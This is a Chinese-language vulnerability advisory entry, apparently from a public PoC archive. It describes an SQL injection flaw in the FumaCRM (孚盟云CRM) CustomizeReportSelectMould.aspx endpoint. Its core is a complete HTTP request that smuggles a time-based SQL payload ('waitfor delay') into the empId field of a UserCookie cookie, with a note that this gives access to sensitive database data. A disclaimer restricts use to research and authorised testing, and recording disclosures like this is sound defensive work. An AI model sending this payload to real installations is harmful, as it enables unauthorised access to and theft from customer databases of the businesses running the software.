---
title: 孚盟云 CRM /m/Dingding/CustomizeReport/CustomizeReportSelectMould.aspx SQL 注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 孚盟云
product: 孚盟云CRM
published: '2026-04-30'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/qaS_d7T1ytDuaWz5OkVLbUc_42wxFOLZPP1jMFDCT_fXNs4x2BcB5JikTVborthJ5_Nv0J7lqSButCGg_QNo4gLKsYsR-8k8_k2yq47tU9piFCovhcvZSlH-UO0lRwODcCSzPg
references:
- https://mrxn.net/jswz/fumacrm-Dingding-CustomizeReport-CustomizeReportSelectMould-sqli.html
---

# 孚盟云 CRM /m/Dingding/CustomizeReport/CustomizeReportSelectMould.aspx SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/qaS_d7T1ytDuaWz5OkVLbUc_42wxFOLZPP1jMFDCT_fXNs4x2BcB5JikTVborthJ5_Nv0J7lqSButCGg_QNo4gLKsYsR-8k8_k2yq47tU9piFCovhcvZSlH-UO0lRwODcCSzPg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：孚盟云CRM
- **收录日期**：2026-04-30
- **PoC 状态**：Public

## 描述

孚盟云CRM（FumaCRM）是上海孚盟软件有限公司推出的一款面向外贸企业的客户关系管理系统，提供客户管理、销售管理、邮件营销、订单管理等核心功能，广泛应用于外贸、制造、商贸等行业。孚盟云CRM的 /m/Dingding/CustomizeReport/CustomizeReportSelectMould.aspx 接口存在SQL注入漏洞，攻击者可通过 Cookie 构造恶意SQL语句，获取数据库敏感信息。

## PoC

```http
GET /m/Dingding/CustomizeReport/CustomizeReportSelectMould.aspx HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Kubuntu; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/128.0.0.0 Safari/537.36
Connection: close
Cookie: UserCookie={"empId":"admin'waitfor delay'0:0:8'--","corpId": "1"}; ASP.NET_SessionId=rItiO7BoHIs1wTLbe0KCddvt
Accept-Encoding: gzip
```

独立文件：[`pocs/2026/2026_孚盟云-crm-m-dingding-customizereport-customizereportselectmould-aspx-sql-注入漏洞.http`](../../pocs/2026/2026_孚盟云-crm-m-dingding-customizereport-customizereportselectmould-aspx-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://mrxn.net/jswz/fumacrm-Dingding-CustomizeReport-CustomizeReportSelectMould-sqli.html
